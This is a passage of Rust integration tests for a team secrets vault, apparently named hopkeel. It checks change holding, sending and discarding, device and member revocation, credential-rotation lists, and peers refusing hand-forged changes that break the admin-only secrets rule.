        assert_eq!(marco.remote_tip(), Some(after));
        assert!(rows(&marco).is_empty());

        // Ask before sending: every change waits.
        marco.vault.set_hold_all(true);
        marco.edit("Db", |h| h.port = Some(2203));
        let held = marco.head();
        let o = marco.sync();
        assert_eq!(o.pushed, 0, "{o:?}");
        assert_eq!(rows(&marco), vec![held.clone()]);
        marco.vault.set_hold_all(false);
        let o = marco.sync();
        assert_eq!(o.pushed, 1, "{o:?}");
        assert_eq!(marco.remote_tip(), Some(held));
    }

    /// A re-encryption that replaces waiting changes with one new change (an incoming removal)
    /// mints a new id: it still waits unless everything it replaced was sent.
    pub fn a_reencrypted_waiting_change_still_waits(w: Where, rt: tokio::runtime::Handle) {
        let (mut priya, mut marco) = team(&w, &rt);
        let ana = dev("ana-laptop");
        priya
            .vault
            .put_members(&member_of(&ana.ks, &priya.dev.ks))
            .unwrap();
        priya
            .vault
            .put_access(&[
                Grant {
                    person: marco.dev.ks.person(),
                    area: "prod/".into(),
                    level: Level::Editor,
                },
                Grant {
                    person: ana.ks.person(),
                    area: "prod/".into(),
                    level: Level::Viewer,
                },
            ])
            .unwrap();
        assert_eq!(priya.sync().pushed, 2);
        let _ = marco.sync();
        let to = to_me(&marco);
        marco
            .vault
            .batch(
                |_| "add Cache".into(),
                |v| {
                    let (s, _) = v.put_secret(SecretString::from("c-pw"), &to)?;
                    let mut h = host("Cache");
                    h.proxy = Some(hopkeel_core::model::Proxy {
                        kind: hopkeel_core::model::ProxyKind::Socks5,
                        host: "proxy.example.com".into(),
                        port: 1080,
                        username: None,
                        password: Some(s),
                    });
                    v.put_host(&prod(), h)
                },
            )
            .unwrap();
        let queued = marco.head();
        priya.vault.remove_member(ana.ks.person()).unwrap();
        assert_eq!(priya.sync().pushed, 1);
        let tip = marco.remote_tip();
        let o = marco.sync();
        assert_eq!((o.resealed.len(), o.pushed), (1, 0), "{o:?}");
        assert_eq!(
            marco.remote_tip(),
            tip,
            "the re-encrypted change still waits"
        );
        let r = rows(&marco);
        assert_eq!(r.len(), 1);
        assert_ne!(r[0], queued, "a new id");
        let o = marco.send();
        assert_eq!(o.pushed, 1, "{o:?}");
        assert!(rows(&marco).is_empty());
    }

    // ---- R2 fix round 1 (security review) ----

    /// Changing an existing secret's value (not a re-seal of the same value) waits too.
    pub fn changing_an_existing_secret_value_waits(w: Where, rt: tokio::runtime::Handle) {
        let (_priya, mut marco) = team(&w, &rt);
        let (s, _) = marco
            .vault
            .put_secret(SecretString::from("old"), &to_me(&marco))
            .unwrap();
        assert!(marco.send().pushed > 0);
        let blob = hopkeel_core::crypto::secrets::seal(
            &secrecy::SecretSlice::from(b"new".to_vec()),
            &to_me(&marco),
        )
        .unwrap();
        signed_change(&marco, &format!("secrets/{s}.age"), &blob, "secret: update");
        let changed = marco.head();
        let o = marco.sync();
        assert_eq!(o.pushed, 0, "{o:?}");
        assert_eq!(rows(&marco), vec![changed]);
    }

    /// A rewound remote never turns teammates' changes into "yours": Ready to send lists nothing
    /// while the history is rewritten, and nothing of theirs can be discarded.
    pub fn a_rewound_remote_lists_nothing_and_discards_nothing(
        w: Where,
        rt: tokio::runtime::Handle,
    ) {
        let (mut priya, mut marco) = team(&w, &rt);
        let old = marco.head();
        // Priya's secret (a change that waits on her device) comes onto Marco's line once sent.
        priya
            .vault
            .put_secret(SecretString::from("p"), &to_me(&priya))
            .unwrap();
        assert_eq!(priya.send().pushed, 1);
        let _ = marco.sync();
        let theirs = marco.head();
        assert!(rows(&marco).is_empty());
        let mut s = GitStore::open(&priya.root).unwrap();
        let tip = priya.remote.fetch(&mut s).unwrap().unwrap();
        assert_eq!(
            priya.remote.push(&s, &old, Some(&tip)).unwrap(),
            PushOutcome::Pushed
        );
        let o = marco.sync();
        assert_eq!(o.state, SyncState::HistoryRewritten, "{o:?}");
        assert!(rows(&marco).is_empty(), "{:?}", rows(&marco));
        let trusted = marco.trust.trusted_head.clone();
        assert!(outbox::discard(
            &mut marco.vault,
            &*marco.dev.ks,
            trusted.as_ref(),
            &theirs,
            3
        )
        .is_err());
        assert_eq!(marco.head(), theirs, "nothing reset");
        // The security refusal counts exactly the list: nothing.
        let st = GitStore::open(&marco.root).unwrap();
        let scope = outbox::Scope {
            team: true,
            hold_all: marco.vault.hold_all(),
            trusted: trusted.as_ref(),
        };
        outbox::refuse_if_waiting(&st, &*marco.dev.ks, scope).unwrap();
        // Without the trusted head to bound it, only this device's own changes are ever listed.
        assert!(outbox::waiting(&marco.vault, &*marco.dev.ks, None)
            .unwrap()
            .is_empty());
        // An emptied remote (its main deleted) lists nothing either.
        if let Where::Bare(p) = &w {
            let r = git2::Repository::open_bare(p).unwrap();
            r.find_reference("refs/heads/main")
                .unwrap()
                .delete()
                .unwrap();
            let o = marco.sync();
            assert_eq!(o.state, SyncState::HistoryRewritten, "{o:?}");
            assert!(rows(&marco).is_empty(), "{:?}", rows(&marco));
        }
    }

    /// A revoke (a member removal) is never held, even with "Ask before sending" on: the next
    /// round sends it without Send.
    pub fn a_revoke_goes_out_without_send(w: Where, rt: tokio::runtime::Handle) {
        let (mut priya, marco) = team(&w, &rt);
        priya.vault.set_hold_all(true);
        priya.vault.remove_member(marco.dev.ks.person()).unwrap();
        let o = priya.sync();
        assert_eq!(o.pushed, 1, "{o:?}");
        assert_eq!(priya.remote_tip(), Some(priya.head()));
        assert!(rows(&priya).is_empty());
    }

    /// A revoke behind a waiting change would wait with it: it is refused instead, naming what
    /// waits, and nothing is written.
    pub fn a_revoke_is_refused_while_a_change_waits(w: Where, rt: tokio::runtime::Handle) {
        let (mut priya, marco) = team(&w, &rt);
        priya
            .vault
            .put_secret(SecretString::from("pw"), &to_me(&priya))
            .unwrap();
        let head = priya.head();
        let e = priya
            .vault
            .remove_member(marco.dev.ks.person())
            .unwrap_err();
        assert!(
            matches!(&e, CoreError::WaitingToSend(n) if n == "1 change"),
            "{e:?}"
        );
        assert_eq!(
            e.to_string(),
            "Send or discard the 1 change waiting to be sent first."
        );
        assert_eq!(priya.head(), head);
        assert!(priya.vault.put_admin_only_secrets(true).is_err());
        // Once sent, it goes ahead.
        assert!(priya.send().pushed > 0);
        priya.vault.remove_member(marco.dev.ks.person()).unwrap();
    }

    /// A member's hand-signed `rules.toml` (turning the admin-only rule off) is refused by the
    /// verifier: it never goes out.
    pub fn the_verifier_refuses_a_members_rules_change(w: Where, rt: tokio::runtime::Handle) {
        let (mut priya, mut marco) = team(&w, &rt);
        priya.vault.put_admin_only_secrets(true).unwrap();
        assert_eq!(priya.sync().pushed, 1);
        let _ = marco.sync();
        let tip = marco.remote_tip();
        signed_change(
            &marco,
            ".hopkeel/rules.toml",
            b"admin_only_secrets = false\n",
            "vault: rules",
        );
        let o = marco.sync();
        assert!(
            matches!(o.state, SyncState::LocalChangesRefused { .. }),
            "{o:?}"
        );
        assert_eq!(marco.remote_tip(), tip);
    }

    // ---- R2 fix round 2 (re-review 1) ----

    /// An unverified outside commit on the remote (Waiting for review) never hides this device's
    /// own waiting change: it is listed, the security refusal counts exactly the list, Send pushes
    /// it, and a revoke then goes ahead.
    pub fn waiting_for_review_still_lists_and_sends_own_changes(
        w: Where,
        rt: tokio::runtime::Handle,
    ) {
        let (mut priya, marco) = team(&w, &rt);
        priya
            .vault
            .put_secret(SecretString::from("pw"), &to_me(&priya))
            .unwrap();
        let mine = priya.head();
        let u = outside_edit(&w, &rt);
        let o = priya.sync();
        assert!(
            matches!(o.state, SyncState::WaitingForReview { .. }),
            "{o:?}"
        );
        assert_eq!(rows(&priya), vec![mine.clone()]);
        let e = priya
            .vault
            .remove_member(marco.dev.ks.person())
            .unwrap_err();
        assert_eq!(
            e.to_string(),
            format!(
                "Send or discard the {} change waiting to be sent first.",
                rows(&priya).len()
            )
        );
        // Send marks it sent; the engine pushes nothing past an unverified change, so it goes out
        // once the review clears, and is no longer the person's to send meanwhile.
        let o = priya.send();
        assert_eq!(o.pushed, 0, "{o:?}");
        assert!(rows(&priya).is_empty());
        priya.vault.remove_member(marco.dev.ks.person()).unwrap();
        accept_here(&mut priya, &u);
        let o = priya.sync();
        assert!(o.pushed >= 2, "the secret and the removal went out: {o:?}");
        assert_eq!(priya.remote_tip(), Some(priya.head()));
    }

    /// One change that touches `.hopkeel/` and adds a new secret still waits: the security-change
    /// exemption covers same-value re-seals only.
    pub fn a_hopkeel_change_adding_a_secret_waits(w: Where, rt: tokio::runtime::Handle) {
        let (mut priya, marco) = team(&w, &rt);
        let to = to_me(&priya);
        let person = marco.dev.ks.person();
        priya
            .vault
            .batch(
                |_| "access and a secret".into(),
                |v| {
                    v.put_secret(SecretString::from("pw"), &to)?;
                    v.put_access(&[Grant {
                        person,
                        area: "prod/".into(),
                        level: Level::Viewer,
                    }])
                },
            )
            .unwrap();
        let both = priya.head();
        let o = priya.sync();
        assert_eq!(o.pushed, 0, "{o:?}");
        assert_eq!(rows(&priya), vec![both]);
    }

    /// Owner R3: a host moved from Personal into the team vault carries its sealed value as a new
    /// secret, so the move's change waits in Ready to send like any other; nothing leaves the
    /// device until Send, and then another member opens the value.
    pub fn a_moved_secret_waits_until_sent_and_another_member_opens_it(
        w: Where,
        rt: tokio::runtime::Handle,
    ) {
        use hopkeel_core::model::EnvValue;
        use hopkeel_core::vault::{copy_between, Selection};
        let (mut priya, mut marco) = team(&w, &rt);
        let sent = marco.remote_tip().unwrap();
        let d = TempDir::new().unwrap();
        let mut mine = Vault::create(d.path(), "Personal", Some(marco.dev.ks.clone())).unwrap();
        mine.anchor_if_needed(&marco.dev.ks.recovery_recipient())
            .unwrap();
        let (s, _) = mine
            .put_secret(SecretString::from("moved-pw"), &to_me(&marco))
            .unwrap();
        let mut h = host("Gpu");
        h.env.insert("TOKEN".into(), EnvValue::Sealed { sealed: s });
        let lab = FolderPath::new(vec!["lab".into()]).unwrap();
        mine.put_host(&lab, h.clone()).unwrap();
        let sel = Selection {
            hosts: &[h.id],
            folders: &[],
            also: &[],
            held: &[],
            keep_run: None,
        };
        let out = copy_between(
            &mut mine,
            &mut marco.vault,
            &sel,
            &prod(),
            &marco.dev.ks,
            true,
        )
        .unwrap();
        assert!(out.kept.is_none(), "{:?}", out.kept);
        assert_eq!(mine.hosts().count(), 0, "moved, not copied");
        let moved = marco.head();
        for _ in 0..2 {
            let o = marco.sync();
            assert_eq!(
                (o.state.clone(), o.pushed),
                (SyncState::UpToDate, 0),
                "{o:?}"
            );
        }
        assert_eq!(marco.remote_tip(), Some(sent), "nothing left the device");
        assert_eq!(rows(&marco), vec![moved.clone()]);

        let o = marco.send();
        assert_eq!(
            (o.state.clone(), o.pushed),
            (SyncState::UpToDate, 1),
            "{o:?}"
        );
        assert_eq!(marco.remote_tip(), Some(moved));
        assert!(rows(&marco).is_empty());

        let o = priya.sync();
        assert_eq!(o.state, SyncState::UpToDate, "{o:?}");
        let id = priya.host("Gpu").env["TOKEN"].sealed_id().unwrap();
        let pw = priya.vault.get_secret(id, &priya.dev.ks).unwrap();
        assert_eq!(pw.expose_secret(), "moved-pw");
    }

    /// Discarding a waiting change drops it from this device (a recovery ref keeps it); it never
    /// reaches the remote.
    pub fn discard_removes_waiting_change(w: Where, rt: tokio::runtime::Handle) {
        let (_priya, mut marco) = team(&w, &rt);
        let before = marco.head();
        let (s, _) = marco
            .vault
            .put_secret(SecretString::from("pw-2"), &to_me(&marco))
            .unwrap();
        let secret = marco.head();
        let o = marco.sync();
        assert_eq!(o.pushed, 0, "{o:?}");
        assert_eq!(rows(&marco), vec![secret.clone()]);
        let kept = outbox::discard(
            &mut marco.vault,
            &*marco.dev.ks,
            marco.trust.trusted_head.as_ref(),
            &secret,
            9,
        )
        .unwrap();
        assert_eq!(kept, "refs/hopkeel/discarded/9");
        let st = GitStore::open(&marco.root).unwrap();
        assert_eq!(st.get_ref(&kept).unwrap(), Some(secret));
        assert_eq!(marco.head(), before);
        assert!(marco.vault.get_secret(s, &marco.dev.ks).is_err());
        assert!(rows(&marco).is_empty());
        let o = marco.sync();
        assert_eq!((o.state, o.pushed), (SyncState::UpToDate, 0));
        assert_eq!(marco.remote_tip(), Some(before));
        // Only a waiting change can be discarded.
        let head = marco.head();
        assert!(outbox::discard(
            &mut marco.vault,
            &*marco.dev.ks,
            marco.trust.trusted_head.as_ref(),
            &head,
            10
        )
        .is_err());
    }

    /// "Only admins can add, change or remove keys and passwords": refused in core for a member,
    /// before a commit, with the reason; a change made past that check is refused by the verifier
    /// too.
    pub fn admin_only_secrets_refused_in_core_for_member(w: Where, rt: tokio::runtime::Handle) {
        let (mut priya, mut marco) = team(&w, &rt);
        assert!(!priya.vault.policy().admin_only_secrets, "off by default");
        priya.vault.put_admin_only_secrets(true).unwrap();
        assert!(priya.vault.policy().admin_only_secrets);
        assert_eq!(priya.sync().pushed, 1);
        assert_eq!(marco.sync().applied.len(), 1);
        assert!(marco.vault.policy().admin_only_secrets);
        let head = marco.head();
        let e = marco
            .vault
            .put_secret(SecretString::from("pw"), &to_me(&marco))
            .unwrap_err();
        assert!(
            matches!(&e, CoreError::Forbidden(m) if m == ADMIN_ONLY_SECRETS),
            "{e:?}"
        );
        assert_eq!(marco.head(), head, "nothing committed");
        // Only an admin writes the vault's rules.
        assert!(marco.vault.put_admin_only_secrets(false).is_err());
        assert_eq!(marco.head(), head);
        // Past the local check (a hand-made signed change): the verifier refuses it.
        let id = EntityId::new();
        let blob = hopkeel_core::crypto::secrets::seal(
            &secrecy::SecretSlice::from(b"pw".to_vec()),
            &to_me(&marco),
        )
        .unwrap();
        std::fs::create_dir_all(marco.root.join("secrets")).unwrap();
        signed_change(&marco, &format!("secrets/{id}.age"), &blob, "secret: add");
        let forged = marco.head();
        outbox::release(
            &mut marco.vault,
            &*marco.dev.ks,
            marco.trust.trusted_head.as_ref(),
            &forged,
        )
        .unwrap();
        let o = marco.sync();
        assert!(
            matches!(o.state, SyncState::LocalChangesRefused { .. }),
            "{o:?}"
        );
        assert_eq!(marco.remote_tip(), Some(head));
        // An admin still adds them.
        priya
            .vault
            .put_secret(SecretString::from("pw"), &to_me(&priya))
            .unwrap();
    }

    /// The admin-only rule covers changing a value too (owner 2026-11-22): a member's hand-made
    /// change of an existing secret's value, sealed to the same readers so a peer opens both
    /// versions and compares, is refused on their own device and, pushed past that, by a peer.
    pub fn a_members_value_change_is_refused_by_a_peer(w: Where, rt: tokio::runtime::Handle) {
        let (mut priya, mut marco) = team(&w, &rt);
        priya.vault.put_admin_only_secrets(true).unwrap();
        let readers = [
            priya.dev.ks.device_recipient(),
            marco.dev.ks.device_recipient(),
        ];
        let (id, _) = priya
            .vault
            .put_secret(SecretString::from("pw"), &readers)
            .unwrap();
        assert!(priya.send().pushed > 0);
        let _ = marco.sync();
        let tip = marco.remote_tip().unwrap();
        let blob = hopkeel_core::crypto::secrets::seal(
            &secrecy::SecretSlice::from(b"other".to_vec()),
            &readers,
        )
        .unwrap();
        signed_change(
            &marco,
            &format!("secrets/{id}.age"),
            &blob,
            "secret: change",
        );
        let forged = marco.head();
        outbox::release(
            &mut marco.vault,
            &*marco.dev.ks,
            marco.trust.trusted_head.as_ref(),
            &forged,
        )
        .unwrap();
        let o = marco.sync();
        assert!(
            matches!(o.state, SyncState::LocalChangesRefused { .. }),
            "{o:?}"
        );
        assert_eq!(marco.remote_tip().as_ref(), Some(&tip));
        // Pushed by hand: Priya's device refuses it and keeps the value it trusts.
        assert_eq!(
            marco
                .remote
                .push(marco.vault.store().unwrap(), &forged, None)
                .unwrap(),
            PushOutcome::Pushed
        );
        let o = priya.sync();
        assert!(
            matches!(o.state, SyncState::WaitingForReview { .. }),
            "{o:?}"
        );
        assert_eq!(priya.trust.trusted_head, Some(tip));
        let pw = priya.vault.get_secret(id, &priya.dev.ks).unwrap();
        assert_eq!(secrecy::ExposeSecret::expose_secret(&pw), "pw");
    }

    /// Owner ruling (strict): under the rule a member's new device gets its keys from an admin's
    /// device. The member adds it without any re-seal; the admin's next round re-seals for it;
    /// the device then joins, walks the history from genesis, trusts all of it and opens the key.
    pub fn a_members_new_device_gets_its_keys_from_an_admin(w: Where, rt: tokio::runtime::Handle) {
        let (mut priya, mut marco) = team(&w, &rt);
        priya.vault.put_admin_only_secrets(true).unwrap();
        let readers = [
            priya.dev.ks.device_recipient(),
            marco.dev.ks.device_recipient(),
        ];
        let (id, _) = priya
            .vault
            .put_secret(SecretString::from("pw"), &readers)
            .unwrap();
        // Db (prod/, Marco edits it) uses it: Marco reads it by the policy.
        priya.edit("Db", |h| {
            h.env.insert(
                "K".into(),
                hopkeel_core::model::EnvValue::Sealed { sealed: id },
            );
        });
        assert!(priya.send().pushed > 0);
        let _ = marco.sync();
        let phone = dev("marco-phone");
        let pd = hopkeel_core::pairing::PairDevice {
            id: phone.ks.device(),
            name: phone.ks.device_name().to_owned(),
            os: "linux".into(),
            age: phone.ks.age_recipient().to_string(),
            ssh: phone.ks.public_key().to_openssh().unwrap(),
        };
        let ch = marco.vault.add_own_device(&pd, &|_, _| {}).unwrap();
        assert_eq!(ch.waiting, 1, "{ch:?}");
        let o = marco.sync();
        assert_eq!(
            (o.state.clone(), o.pushed),
            (SyncState::UpToDate, 1),
            "{o:?}"
        );
        let blob = |p: &Peer| std::fs::read(p.root.join(format!("secrets/{id}.age"))).unwrap();
        let opens =
            |b: &[u8]| hopkeel_core::crypto::secrets::open(b, phone.ks.device_identity()).is_ok();
        assert!(!opens(&blob(&marco)), "not before an admin re-seals");
        // The admin's round re-seals for the new device and sends it.
        let o = priya.sync();
        assert_eq!(o.resealed.len(), 1, "{o:?}");
        let o = priya.send();
        assert_eq!(o.state, SyncState::UpToDate, "{o:?}");
        // Marco's device takes the admin's re-seal; his own device never re-sealed.
        let o = marco.sync();
        assert!(o.unverified.is_empty(), "{o:?}");
        assert!(opens(&blob(&marco)));
        // The new device clones: from genesis, everything verifies (`join` checks the walk reaches
        // the tip), and it opens the key. (This test device has its own person id, so the vault
        // opens it as a stranger: NotAMember; a real pairing adopts the person.)
        let identity = phone.ks.device_identity().clone();
        let (p, _) = join(&w, "marco", phone, &rt);
        assert_eq!(p.trust.trusted_head, priya.remote_tip());
        let plain = hopkeel_core::crypto::secrets::open(&blob(&p), &identity).unwrap();
        assert_eq!(secrecy::ExposeSecret::expose_secret(&plain), b"pw");
    }

    /// Owner ruling 2026-11-23: Marco (a member) revokes his own phone; peers refuse a member's
    /// list, so the next admin app online writes it, signed. Priya comes online first and writes
    /// it; Ana, a second admin, then writes none (one list per revoke); Marco sees it. A member's
    /// change that revokes nothing leads to no list.
    pub fn an_admin_lists_a_members_own_device_revoke(w: Where, rt: tokio::runtime::Handle) {
        let (mut priya, mut marco) = team(&w, &rt);
        let ana = dev("ana-laptop");
        let mut a = member_of(&ana.ks, &priya.dev.ks);
        a.role = Role::Admin;
        priya.vault.put_members(&a).unwrap();
        // A sealed variable on Db (prod/, Marco edits it): Marco's devices read it.
        let readers = [priya.dev.ks.device_recipient()];
        let (id, _) = priya
            .vault
            .put_secret(SecretString::from("pw".to_owned()), &readers)
            .unwrap();
        priya.edit("Db", |h| {
            h.env.insert(
                "K".into(),
                hopkeel_core::model::EnvValue::Sealed { sealed: id },
            );
        });
        assert!(priya.send().pushed > 0);
        let (mut ana, err) = join(&w, "priya", ana, &rt);
        assert!(err.is_none(), "{err:?}");
        let _ = marco.sync();
        // Marco pairs a phone, Priya's app shares the keys with it, then Marco revokes it.
        let phone = dev("marco-phone");
        let pd = hopkeel_core::pairing::PairDevice {
            id: phone.ks.device(),
            name: phone.ks.device_name().to_owned(),
            os: "linux".into(),
            age: phone.ks.age_recipient().to_string(),
            ssh: phone.ks.public_key().to_openssh().unwrap(),
        };
        marco.vault.add_own_device(&pd, &|_, _| {}).unwrap();
        assert_eq!(marco.send().state, SyncState::UpToDate);
        let _ = priya.send();
        let _ = ana.sync();
        let _ = marco.sync();
        // A plain member edit first: no revoke, no list.
        marco.edit("Web", |h| h.label = "Web-1".into());
        assert_eq!(marco.send().state, SyncState::UpToDate);
        let _ = priya.send();
        assert!(priya
            .vault
            .rotation_lists(&priya.dev.ks)
            .unwrap()
            .is_empty());
        marco
            .vault
            .remove_own_device(phone.ks.device(), &|_, _| {})
            .unwrap();
        assert!(
            marco
                .vault
                .rotation_lists(&marco.dev.ks)
                .unwrap()
                .is_empty(),
            "a member's own revoke writes no list"
        );
        assert_eq!(marco.send().state, SyncState::UpToDate);

        // Priya comes online: the list is written, signed by her, and sent.
        let o = priya.send();
        assert_eq!(o.state, SyncState::UpToDate, "{o:?}");
        let lists = priya.vault.rotation_lists(&priya.dev.ks).unwrap();
        assert_eq!(lists.len(), 1, "{lists:?}");
        assert_eq!(lists[0].device.as_deref(), Some("marco-phone"));
        assert_eq!(lists[0].person, marco.dev.ks.person());
        assert!(lists[0].items.iter().any(|i| i.item.secret == id));
        // Ana comes online later: it is there already, she writes none.
        let o = ana.send();
        assert!(o.unverified.is_empty(), "{o:?}");
        let lists = |p: &Peer| {
            std::fs::read_dir(p.root.join(".hopkeel/rotate"))
                .map(|d| {
                    d.filter_map(Result::ok)
                        .filter(|e| e.path().is_file())
                        .count()
                })
                .unwrap_or(0)
        };
        assert_eq!(lists(&ana), 1);
        // Marco sees it.
        let o = marco.sync();
        assert!(o.unverified.is_empty(), "{o:?}");
        assert_eq!(marco.vault.rotation_lists(&marco.dev.ks).unwrap().len(), 1);
        assert_eq!(lists(&marco), 1);
        // Both admins again: still one.
        let _ = priya.send();
        let _ = ana.send();
        assert_eq!(lists(&priya), 1);

        // Marco (an editor of prod/) marks it changed; the mark travels and peers verify it.
        let removal = marco.vault.rotation_lists(&marco.dev.ks).unwrap()[0].removal;
        marco.vault.mark_rotated(removal, id).unwrap();
        assert_eq!(marco.send().state, SyncState::UpToDate);
        let o = priya.sync();
        assert!(o.unverified.is_empty(), "{o:?}");
        assert!(priya
            .vault
            .rotation_lists(&priya.dev.ks)
            .unwrap()
            .is_empty());
    }

    /// Marco pairs `name` (Priya's app shares the keys with it unless the admin-only rule makes
    /// it wait), then revokes it; both sent. Returns the sealed variable's id.
    fn marco_revokes(
        priya: &mut Peer,
        marco: &mut Peer,
        name: &str,
        id: EntityId,
        share: bool,
    ) -> EntityId {
        let d = dev(name);
        let pd = hopkeel_core::pairing::PairDevice {
            id: d.ks.device(),
            name: d.ks.device_name().to_owned(),
            os: "linux".into(),
            age: d.ks.age_recipient().to_string(),
            ssh: d.ks.public_key().to_openssh().unwrap(),
        };
        marco.vault.add_own_device(&pd, &|_, _| {}).unwrap();
        assert_eq!(marco.send().state, SyncState::UpToDate);
        if share {
            let _ = priya.send();
            let _ = marco.sync();
        }
        marco
            .vault
            .remove_own_device(d.ks.device(), &|_, _| {})
            .unwrap();
        assert_eq!(marco.send().state, SyncState::UpToDate);
        id
    }

    /// Priya and Marco with a sealed variable on Db that Marco reads.
    fn with_db_secret(w: &Where, rt: &tokio::runtime::Handle) -> (Peer, Peer, EntityId) {
        let (mut priya, mut marco) = team(w, rt);
        let readers = [priya.dev.ks.device_recipient()];
        let (id, _) = priya
            .vault
            .put_secret(SecretString::from("pw".to_owned()), &readers)
            .unwrap();
        priya.edit("Db", |h| {
            h.env.insert(
                "K".into(),
                hopkeel_core::model::EnvValue::Sealed { sealed: id },
            );
        });
        assert!(priya.send().pushed > 0);
        let _ = marco.sync();
        (priya, marco, id)
    }

    fn list_files(p: &Peer) -> usize {
        std::fs::read_dir(p.root.join(".hopkeel/rotate"))
            .map(|d| {
                d.filter_map(Result::ok)
                    .filter(|e| e.path().is_file())
                    .count()
            })
            .unwrap_or(0)
    }

    /// Something in the way of the list's folder, so writing it fails this round.
    fn block_lists(p: &Peer, on: bool) {
        let at = p.root.join(".hopkeel/rotate");
        if on {
            std::fs::write(&at, b"in the way").unwrap();
        } else {
            std::fs::remove_file(&at).unwrap();
        }
    }

    /// Tiny round N2: the list is derived from history every admin round, so a round that fails
    /// to write it (reported, not dropped) is followed by one that does. Also: with "Ask before
    /// sending" on, the list still goes out at once (security changes never wait).
    pub fn a_revoke_list_that_failed_is_written_next_round(w: Where, rt: tokio::runtime::Handle) {
        let (mut priya, mut marco, id) = with_db_secret(&w, &rt);
        marco_revokes(&mut priya, &mut marco, "marco-phone", id, true);
        block_lists(&priya, true);
        let o = priya.sync();
        assert!(!o.revoke_list_errors.is_empty(), "{o:?}");
        block_lists(&priya, false);
        assert_eq!(list_files(&priya), 0);
        priya.vault.set_hold_all(true);
        let o = priya.sync();
        assert!(o.revoke_list_errors.is_empty(), "{o:?}");
        assert_eq!(list_files(&priya), 1);
        assert!(o.pushed > 0, "never waits in Ready to send: {o:?}");
        let o = marco.sync();
        assert!(o.unverified.is_empty(), "{o:?}");
        assert_eq!(marco.vault.rotation_lists(&marco.dev.ks).unwrap().len(), 1);
    }

    /// Tiny round N3: two admins write the same list before either sends; both send, the
    /// identical adds merge cleanly, one list stays.
    pub fn two_admins_write_one_revoke_list_at_once(w: Where, rt: tokio::runtime::Handle) {
        let (mut priya, mut marco, id) = with_db_secret(&w, &rt);
        let ana = dev("ana-laptop");
        let mut a = member_of(&ana.ks, &priya.dev.ks);
        a.role = Role::Admin;
        priya.vault.put_members(&a).unwrap();
        assert_eq!(priya.send().state, SyncState::UpToDate);
        let (mut ana, err) = join(&w, "priya", ana, &rt);
        assert!(err.is_none(), "{err:?}");
        block_lists(&ana, true);
        let _ = ana.sync();
        block_lists(&ana, false);
        marco_revokes(&mut priya, &mut marco, "marco-phone", id, true);
        // Both take the revoke in without writing (blocked), then both write locally.
        for p in [&mut priya, &mut ana] {
            block_lists(p, true);
            let o = p.sync();
            assert!(!o.revoke_list_errors.is_empty(), "{o:?}");
            block_lists(p, false);
            let r = p.vault.list_pending_revokes();
            assert!(r.errors.is_empty(), "{:?}", r.errors);
            assert_eq!(r.written.len(), 1);
        }
        let o = priya.send();
        assert_eq!(o.state, SyncState::UpToDate, "{o:?}");
        let o = ana.send();
        assert_eq!(o.state, SyncState::UpToDate, "{o:?}");
        assert!(o.conflicts.is_empty() && o.unverified.is_empty(), "{o:?}");
        assert_eq!(list_files(&ana), 1);
        let o = priya.sync();
        assert!(o.unverified.is_empty(), "{o:?}");
        assert_eq!(list_files(&priya), 1);
        assert_eq!(priya.vault.rotation_lists(&priya.dev.ks).unwrap().len(), 1);
    }

    /// Tiny round N4: a device that never had a sealed value sealed to it (added and revoked
    /// under the admin-only rule before any admin shared keys with it) gets no list.
    pub fn a_device_that_never_held_a_key_gets_no_list(w: Where, rt: tokio::runtime::Handle) {
        let (mut priya, mut marco, id) = with_db_secret(&w, &rt);
        priya.vault.put_admin_only_secrets(true).unwrap();
        assert_eq!(priya.send().state, SyncState::UpToDate);
        let _ = marco.sync();
        marco_revokes(&mut priya, &mut marco, "marco-tablet", id, false);
        let o = priya.sync();
        assert!(o.revoke_list_errors.is_empty(), "{o:?}");
        assert_eq!(list_files(&priya), 0);
        // A device that did get keys still does.
        marco_revokes(&mut priya, &mut marco, "marco-phone", id, true);
        let _ = priya.sync();
        assert_eq!(list_files(&priya), 1);
    }

    /// Owner 2026-11-22: Priya removes Marco; the list of what they could read rides in the
    /// removal's own change, so Ana's device sees it after a sync; Priya gives the credential a
    /// new value and Ana's device sees it done (it opens both values to compare), so the list
    /// closes for them too.
    pub fn a_removal_lists_credentials_every_member_sees_until_rotated(
        w: Where,
        rt: tokio::runtime::Handle,
    ) {
        let (mut priya, mut marco) = team(&w, &rt);
        let ana = dev("ana-laptop");
        priya
            .vault
            .put_members(&member_of(&ana.ks, &priya.dev.ks))
            .unwrap();
        let editor = |who: &Dev| Grant {
            person: who.ks.person(),
            area: "prod/".into(),
            level: Level::Editor,
        };
        priya
            .vault
            .put_access(&[editor(&marco.dev), editor(&ana)])
            .unwrap();
        let readers = [priya.dev.ks.device_recipient()];
        let sealed = |p: &mut Peer, v: &str| {
            p.vault
                .put_secret(SecretString::from(v.to_owned()), &readers)
                .unwrap()
                .0
        };
        let id = sealed(&mut priya, "pw-1");
        priya.edit("Db", |h| {
            h.env.insert(
                "K".into(),
                hopkeel_core::model::EnvValue::Sealed { sealed: id },
            );
        });
        assert!(priya.send().pushed > 0);
        let (mut ana, err) = join(&w, "marco", ana, &rt);
        assert!(err.is_none(), "{err:?}");
        let _ = marco.sync();

        priya
            .vault
            .remove_person(marco.dev.ks.person(), &|_, _| {})
            .unwrap();
        let o = priya.send();
        assert_eq!(o.state, SyncState::UpToDate, "{o:?}");
        let o = ana.sync();
        assert!(o.unverified.is_empty(), "{o:?}");
        let lists = ana.vault.rotation_lists(&ana.dev.ks).unwrap();
        assert_eq!(lists.len(), 1, "{lists:?}");
        assert_eq!(lists[0].name, "marco-laptop");
        let item = &lists[0].items[0];
        assert_eq!(
            (item.item.label.as_str(), item.item.kind, item.done),
            ("Db", hopkeel_core::policy::CredKind::Env, false)
        );

        // Priya rotates: a new value for K, the old one dropped.
        let id2 = sealed(&mut priya, "pw-2");
        priya.edit("Db", |h| {
            h.env.insert(
                "K".into(),
                hopkeel_core::model::EnvValue::Sealed { sealed: id2 },
            );
        });
        priya.vault.delete_secret(id).unwrap();
        let o = priya.send();
        assert_eq!(o.state, SyncState::UpToDate, "{o:?}");
        let o = ana.sync();
        assert!(o.unverified.is_empty(), "{o:?}");
        assert!(
            ana.vault.rotation_lists(&ana.dev.ks).unwrap().is_empty(),
            "done on Ana's device: the list closed"
        );
    }

    /// Review I1(b): under the rule an admin's automatic re-seal follows only device and recovery
    /// keys a members file changed, never a member's move of who reads a value. Marco (editing
    /// prod/ and staging/) moves Db, holding a sealed variable, to staging/ (Ana reads it) and
    /// renames his own device in the same change; under a v1 rule peers take it, but Priya's
    /// device seals nothing to Ana.
    pub fn admins_auto_reseal_never_follows_a_members_reader_move(
